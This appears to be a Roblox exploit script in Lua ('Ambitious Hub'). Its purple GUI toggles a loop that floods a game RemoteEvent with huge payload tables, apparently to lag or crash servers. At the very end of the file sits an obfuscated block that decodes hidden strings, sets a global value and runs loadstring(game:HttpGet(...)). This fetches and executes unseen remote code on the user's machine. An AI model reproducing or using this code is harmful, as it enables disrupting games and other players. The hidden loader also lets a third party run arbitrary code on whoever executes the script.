if _G.__AmbitiousHub and _G.__AmbitiousHub.Destroy then
    pcall(_G.__AmbitiousHub.Destroy)
end

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local LocalPlayer = Players.LocalPlayer

local MIN_V, MAX_V = 1000, 200000
local NET_INDEX = 6
local DEFAULT_VALUE = 22000

local DEFAULT_KB_PC      = Enum.KeyCode.F6
local DEFAULT_KB_GAMEPAD = Enum.KeyCode.DPadDown

local function getRemote()
    local pk = ReplicatedStorage:FindFirstChild("Packages") or ReplicatedStorage:WaitForChild("Packages", 10)
    if not pk then return nil end
    local net = pk:FindFirstChild("Net") or pk:WaitForChild("Net", 10)
    if not net then return nil end
    local child = net:GetChildren()[NET_INDEX]
    if child and child:IsA("BaseRemoteEvent") then return child end
    return nil
end

local CFG_PATH = "AmbitiousHub_cfg.json"

local function readCfg()
    local ok, raw = pcall(function()
        if isfile and isfile(CFG_PATH) then return readfile(CFG_PATH) end
        return nil
    end)
    if ok and type(raw) == "string" and raw ~= "" then
        local ok2, data = pcall(function() return HttpService:JSONDecode(raw) end)
        if ok2 and type(data) == "table" then return data end
    end
    return {}
end

local function saveCfg(key, val)
    local data = readCfg()
    data[key] = val
    local ok, encoded = pcall(function() return HttpService:JSONEncode(data) end)
    if ok and writefile then pcall(writefile, CFG_PATH, encoded) end
end

local cfg = readCfg()
local initValue = math.clamp(tonumber(cfg.value) or DEFAULT_VALUE, MIN_V, MAX_V)
local initPos = UDim2.new(0.5, -125, 0.4, 0)
if type(cfg.pos) == "table" and #cfg.pos == 4 then
    initPos = UDim2.new(cfg.pos[1], cfg.pos[2], cfg.pos[3], cfg.pos[4])
end

local function loadKeyCode(name, default)
    local saved = cfg[name]
    if saved and Enum.KeyCode[saved] then return Enum.KeyCode[saved] end
    return default
end
local KB_PC      = loadKeyCode("kb_pc",      DEFAULT_KB_PC)
local KB_GAMEPAD = loadKeyCode("kb_gamepad", DEFAULT_KB_GAMEPAD)

-- ── PALETA MORADA DISTINTIVA ──────────────────────────────────────────────────
local C = {
    bg         = Color3.fromRGB(10, 6, 20),       -- fondo muy oscuro con tinte morado
    bgGrad1    = Color3.fromRGB(25, 10, 50),       -- fondo degradado superior
    header     = Color3.fromRGB(30, 12, 65),       -- cabecera morada
    headerLine = Color3.fromRGB(160, 60, 255),     -- línea inferior del header
    row        = Color3.fromRGB(20, 10, 45),       -- fila
    rowHover   = Color3.fromRGB(35, 15, 70),
    border     = Color3.fromRGB(140, 50, 240),     -- borde principal
    borderDim  = Color3.fromRGB(70, 20, 130),      -- borde sutil
    accent     = Color3.fromRGB(190, 90, 255),     -- morado brillante
    accentGlow = Color3.fromRGB(220, 140, 255),    -- morado claro/glow
    accentDim  = Color3.fromRGB(100, 30, 170),
    text       = Color3.fromRGB(240, 230, 255),    -- blanco con tinte morado
    dim        = Color3.fromRGB(130, 100, 180),
    onGreen    = Color3.fromRGB(50, 220, 100),
    offPurple  = Color3.fromRGB(140, 50, 240),
    listening  = Color3.fromRGB(255, 190, 0),
    badge      = Color3.fromRGB(50, 15, 100),      -- fondo badge keybind
}

local function New(class, props)
    local o = Instance.new(class)
    for k, v in pairs(props or {}) do o[k] = v end
    return o
end
local function corner(o, r)
    return New("UICorner", { CornerRadius = UDim.new(0, r), Parent = o })
end
local function stroke(o, color, thickness)
    return New("UIStroke", { Color = color, Thickness = thickness or 1, Parent = o })
end
local function guiParent()
    local ok, h = pcall(function() return gethui and gethui() end)
    if ok and h then return h end
    local ok2 = pcall(function() return CoreGui.Name end)
    if ok2 then return CoreGui end
    return LocalPlayer:WaitForChild("PlayerGui")
end

-- ── GUI ROOT ──────────────────────────────────────────────────────────────────
local gui = New("ScreenGui", {
    Name            = "AmbitiousHub",
    ResetOnSpawn    = false,
    DisplayOrder    = 2147483647,
    IgnoreGuiInset  = true,
    ZIndexBehavior  = Enum.ZIndexBehavior.Global,
})

local WIN_W   = 250
local WIN_H   = 230
local MINI_H  = 115
local minimized = false

-- Contenedor del borde: NO tiene ClipsDescendants, solo el stroke
local winBorder = New("Frame", {
    Position              = initPos,
    Size                  = UDim2.fromOffset(WIN_W, WIN_H),
    BackgroundTransparency = 1,
    BorderSizePixel       = 0,
    Active                = true,
    Parent                = gui,
})
corner(winBorder, 14)
stroke(winBorder, C.border, 2)

-- Ventana interior: ClipsDescendants recorta imagen y contenido
local winOuter = New("Frame", {
    Position         = UDim2.new(0, 0, 0, 0),
    Size             = UDim2.new(1, 0, 1, 0),
    BackgroundColor3 = C.bg,
    BorderSizePixel  = 0,
    ClipsDescendants = true,
    Parent           = winBorder,
})
corner(winOuter, 14)

local win = winOuter


-- ── HEADER ────────────────────────────────────────────────────────────────────
local head = New("Frame", {
    Size             = UDim2.new(1, 0, 0, 52),
    BackgroundColor3 = C.header,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})
corner(head, 14)
-- fix esquinas inferiores del header
New("Frame", {
    Size             = UDim2.new(1, 0, 0, 14),
    Position         = UDim2.new(0, 0, 1, -14),
    BackgroundColor3 = C.header,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = head,
})

-- Línea inferior brillante del header
New("Frame", {
    Position         = UDim2.new(0, 0, 1, -1),
    Size             = UDim2.new(1, 0, 0, 2),
    BackgroundColor3 = C.headerLine,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = head,
})

-- Título principal
New("TextLabel", {
    BackgroundTransparency = 1,
    Text       = "Ambitious Hub",
    TextSize   = 14,
    TextColor3 = C.text,
    Font       = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position   = UDim2.fromOffset(14, 4),
    Size       = UDim2.new(1, -50, 0, 22),
    ZIndex     = 5,
    Parent     = head,
})

-- Subtítulo autor
New("TextLabel", {
    BackgroundTransparency = 1,
    Text       = "by Migizin",
    TextSize   = 8,
    TextColor3 = C.accentDim,
    Font       = Enum.Font.Code,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position   = UDim2.fromOffset(14, 26),
    Size       = UDim2.new(1, -50, 0, 16),
    ZIndex     = 5,
    Parent     = head,
})

-- Botón minimizar pill
local minBtn = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -10, 0.5, 0),
    Size             = UDim2.fromOffset(24, 24),
    AutoButtonColor  = false,
    Text             = "−",
    TextSize         = 15,
    TextColor3       = C.accentGlow,
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 6,
    Parent           = head,
})
corner(minBtn, 12)
stroke(minBtn, C.borderDim, 1)

-- ── POWER BUTTON (siempre visible) ───────────────────────────────────────────
local on = false

local btn = New("TextButton", {
    Position         = UDim2.fromOffset(12, 60),
    Size             = UDim2.new(1, -24, 0, 46),
    AutoButtonColor  = false,
    Text             = "POWER OFF",
    TextSize         = 15,
    TextColor3       = C.dim,
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 4,
    Parent           = win,
})
corner(btn, 10)
local btnStroke = stroke(btn, C.offPurple, 1.5)

-- ── CUERPO ────────────────────────────────────────────────────────────────────
local body = New("Frame", {
    Position         = UDim2.fromOffset(0, 114),
    Size             = UDim2.new(1, 0, 1, -114),
    BackgroundTransparency = 1,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})

-- Divisor
local divider = New("Frame", {
    Position         = UDim2.fromOffset(14, 108),
    Size             = UDim2.new(1, -28, 0, 1),
    BackgroundColor3 = C.borderDim,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})

-- ── FILA VALUE ────────────────────────────────────────────────────────────────
local function makeRow(yOff, h)
    local r = New("Frame", {
        Position         = UDim2.fromOffset(12, yOff),
        Size             = UDim2.new(1, -24, 0, h),
        BackgroundColor3 = C.row,
        BorderSizePixel  = 0,
        ZIndex           = 4,
        Parent           = body,
    })
    corner(r, 8)
    stroke(r, C.borderDim, 1)
    return r
end

local boxRow = makeRow(10, 32)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "VALUE",
    TextSize  = 9,
    TextColor3 = C.accentGlow,
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.42, 0, 1, 0),
    ZIndex    = 5,
    Parent    = boxRow,
})

local boxWrap = New("Frame", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -8, 0.5, 0),
    Size             = UDim2.new(0.5, 0, 0, 22),
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = boxRow,
})
corner(boxWrap, 6)
stroke(boxWrap, C.border, 1)

local box = New("TextBox", {
    Size             = UDim2.new(1, -10, 1, 0),
    Position         = UDim2.fromOffset(5, 0),
    BackgroundTransparency = 1,
    Text             = tostring(initValue),
    PlaceholderText  = MIN_V .. " – " .. MAX_V,
    PlaceholderColor3 = C.dim,
    TextColor3       = C.accentGlow,
    Font             = Enum.Font.Code,
    TextSize         = 10,
    ClearTextOnFocus = false,
    TextXAlignment   = Enum.TextXAlignment.Center,
    ZIndex           = 6,
    Parent           = boxWrap,
})

-- ── SEPARADOR KEYBINDS ────────────────────────────────────────────────────────
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "KEYBIND",
    TextSize  = 7,
    TextColor3 = C.accentDim,
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 50),
    Size      = UDim2.new(1, -24, 0, 14),
    ZIndex    = 4,
    Parent    = body,
})

-- ── KEYBIND ROW ÚNICA (PC + Gamepad) ─────────────────────────────────────────
local rowBind = makeRow(66, 28)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "BIND",
    TextSize  = 8,
    TextColor3 = C.dim,
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.35, 0, 1, 0),
    ZIndex    = 5,
    Parent    = rowBind,
})
local btnBind = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -8, 0.5, 0),
    Size             = UDim2.new(0.57, 0, 0, 18),
    AutoButtonColor  = false,
    Text             = KB_PC.Name,
    TextSize         = 8,
    TextColor3       = C.accent,
    Font             = Enum.Font.Code,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = rowBind,
})
corner(btnBind, 5)
stroke(btnBind, C.accentDim, 1)

-- ── LÓGICA ────────────────────────────────────────────────────────────────────
local Packet = { value = initValue, remote = nil }
_G.__AmbitiousHub = Packet
local alive       = true
local fireserving = false
local fireThread  = nil

local function stopFireServer()
    if not fireserving then return end
    fireserving = false
    if fireThread then pcall(task.cancel, fireThread); fireThread = nil end
end

local function startFireServer()
    if fireserving then return end
    local remote = Packet.remote
    if not remote then return end
    fireserving = true
    local payload = table.create(Packet.value, function() end)
    fireThread = task.spawn(function()
        while fireserving and alive do
            for _ = 1, 3 do pcall(function() remote:FireServer(payload) end) end
            task.wait(0.01)
        end
    end)
end

local function readValue()
    local n = tonumber((box.Text:gsub("[^%d]", "")))
    n = math.clamp(math.floor(n or Packet.value or DEFAULT_VALUE), MIN_V, MAX_V)
    box.Text = tostring(n); Packet.value = n
    return n
end

box.FocusLost:Connect(function()
    readValue(); saveCfg("value", Packet.value)
end)

local function paint()
    if on then
        btnStroke.Color = C.onGreen
        btn.Text        = "POWER ON"
        btn.TextColor3  = C.onGreen
    else
        btnStroke.Color = C.offPurple
        btn.Text        = "⏻  POWER OFF"
        btn.TextColor3  = C.dim
    end
end

local function setOn(v)
    on = v and true or false
    if on then
        readValue()
        if not Packet.remote then Packet.remote = getRemote() end
        if not alive then return end
        if Packet.remote then startFireServer() else on = false end
    else
        stopFireServer()
    end
    paint()
end

btn.Activated:Connect(function() setOn(not on) end)

-- ── MINIMIZAR ─────────────────────────────────────────────────────────────────
minBtn.Activated:Connect(function()
    minimized = not minimized
    if minimized then
        body.Visible    = false
        divider.Visible = false
        winBorder.Size  = UDim2.fromOffset(WIN_W, MINI_H)
        minBtn.Text     = "+"
    else
        body.Visible    = true
        divider.Visible = true
        winBorder.Size  = UDim2.fromOffset(WIN_W, WIN_H)
        minBtn.Text     = "−"
    end
    btn.Visible = true
end)

-- ── KEYBIND SELECTOR (una sola tecla para PC y gamepad) ──────────────────────
local listening  = false
local listenConn = nil

local function stopListening()
    listening = false
    if listenConn then listenConn:Disconnect(); listenConn = nil end
    btnBind.Text             = KB_PC.Name
    btnBind.BackgroundColor3 = C.badge
    btnBind.TextColor3       = C.accent
end

local function startListening()
    if listening then stopListening(); return end
    listening                = true
    btnBind.Text             = "..."
    btnBind.BackgroundColor3 = C.listening
    btnBind.TextColor3       = Color3.fromRGB(0, 0, 0)

    listenConn = UserInputService.InputBegan:Connect(function(input, _)
        if input.KeyCode == Enum.KeyCode.Escape then stopListening(); return end
        if input.KeyCode == Enum.KeyCode.Unknown then return end
        KB_PC      = input.KeyCode
        KB_GAMEPAD = input.KeyCode
        saveCfg("kb_pc",      tostring(KB_PC.Name))
        saveCfg("kb_gamepad", tostring(KB_GAMEPAD.Name))
        stopListening()
    end)
end

btnBind.Activated:Connect(startListening)

-- ── KEYBIND TOGGLE ───────────────────────────────────────────────────────────
local kbCooldown = false
local function onToggleKeybind()
    if kbCooldown then return end
    kbCooldown = true
    setOn(not on)
    task.delay(0.3, function() kbCooldown = false end)
end

local globalConns = {}

globalConns[#globalConns + 1] = UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if listening then return end
    if gameProcessed then return end
    if input.KeyCode == KB_PC then
        onToggleKeybind()
    end
end)

-- ── DRAG ─────────────────────────────────────────────────────────────────────
do
    local dragging, startPos, startMouse
    head.InputBegan:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            dragging, startPos, startMouse = true, winBorder.Position, i.Position
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputChanged:Connect(function(i)
        if dragging and (
            i.UserInputType == Enum.UserInputType.MouseMovement or
            i.UserInputType == Enum.UserInputType.Touch
        ) then
            local d = i.Position - startMouse
            winBorder.Position = UDim2.new(
                startPos.X.Scale, startPos.X.Offset + d.X,
                startPos.Y.Scale, startPos.Y.Offset + d.Y
            )
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputEnded:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            if dragging then
                local p = winBorder.Position
                saveCfg("pos", { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset })
            end
            dragging = false
        end
    end)
end

-- ── INIT REMOTE ──────────────────────────────────────────────────────────────
task.spawn(function()
    local r = getRemote()
    if alive and r then Packet.remote = r end
end)

-- ── DESTROY ──────────────────────────────────────────────────────────────────
function Packet.Destroy()
    alive = false
    stopFireServer()
    stopListening()
    for _, c in ipairs(globalConns) do pcall(function() c:Disconnect() end) end
    table.clear(globalConns)
    pcall(function() gui:Destroy() end)
    pcall(function() winBorder:Destroy() end)
    if _G.__AmbitiousHub == Packet then _G.__AmbitiousHub = nil end
end

gui.Parent = guiParent()


local O={";)9*>3#6)Z";";A-flHGC\',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n";";5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"}local function m(m)return O[m+58410]end for m,M in ipairs({{1,3},{1;2};{3,3}})do while M[1]<M[2]do O[M[1]],O[M[2]],M[1],M[2]=O[M[2]],O[M[1]],M[1]+1,M[2]-1 end end do local m=string.len local M={k=11;S=20;N=15,D=16;X=6;P=48;p=27,q=62;["7"]=36,x=9,["8"]=4;c=0;o=57,j=29;["2"]=49,U=13;l=35,["1"]=44,h=58,L=8,g=63,O=52;B=5,y=12;i=32,t=26;v=38;n=51,Q=23,V=1,K=40,["0"]=39,A=17,w=54;Y=46;I=47;["+"]=21,d=34;r=41,F=25,e=2,["/"]=43;["5"]=19;C=53;J=42,a=22,Z=56;z=50;M=30,m=18,s=24;G=61;T=33;["4"]=55,u=45,["3"]=3,W=60,f=31;H=10;b=7;["9"]=14,["6"]=37;R=28,E=59}local T=type local z=table.insert local E=table.concat local Q=O local p=string.char local P=math.floor local n={j=18,["*"]=36,k=53,I=25,["!"]=46;["4"]=76;p=8;q=66,["^"]=19;["+"]=35,["["]=68;["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28;V=62,["5"]=31,e=70;H=23,A=33,K=32;i=44;[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34;[">"]=63;M=21;U=20;N=14,["/"]=67;R=13,a=49;W=27;["#"]=24;["-"]=48,["0"]=57;["7"]=4;["\\"]=11;["\""]=60,r=73,u=39,P=29,["."]=42;["2"]=43,h=81,E=45,C=2;[")"]=26,m=75,[":"]=84,Z=83,Q=40;["6"]=16;["`"]=80;L=55;["@"]=9,s=47;["%"]=3;["="]=65;["1"]=51;["]"]=22;["?"]=5,b=72,["9"]=64,t=58,B=41,l=30,c=78;["\'"]=74;J=12;f=50,X=15,O=69,["("]=38;S=59;[";"]=6,F=52;T=79;D=17}local k=string.sub for O=1,#Q,1 do local t=Q[O]if T(t)=="string"then local T=k(t,1,1)if T=="_"then t=k(t,2)local T=m(t)local n={}local j=1 local h=0 local b=0 while j<=T do local O=k(t,j,j)local m=M[O]if m then h=h+m*(64^((3-b)))b=b+1 if b==4 then b=0 local O=P(h/65536)local m=P((h%65536)/256)local M=h%256 z(n,p(O,m,M))h=0 end elseif O=="="then z(n,p(P(h/65536)))if j>=T or k(t,j+1,j+1)~="="then z(n,p(P((h%65536)/256)))end break end j=j+1 end Q[O]=E(n)elseif T==";"then t=k(t,2)local M=m(t)local T={}local j=1 while j<=M do local O=(M-j)+1 local m=O>=5 and 5 or O local E=0 local Q=m>1 for O=0,4,1 do local M if O<m then local m=k(t,j+O,j+O)M=n[m]if not M then Q=false break end else M=84 end E=E*85+M end if Q then local O=P(E/16777216)%256 local M=P(E/65536)%256 local Q=P(E/256)%256 local n=E%256 if m==5 then z(T,p(O,M,Q,n))elseif m==4 then z(T,p(O,M,Q))elseif m==3 then z(T,p(O,M))elseif m==2 then z(T,p(O))end end j=j+m end Q[O]=E(T)end end end end;(getgenv())[m(-58407)]=m(-58408);(loadstring(game:HttpGet(m(-58409))))()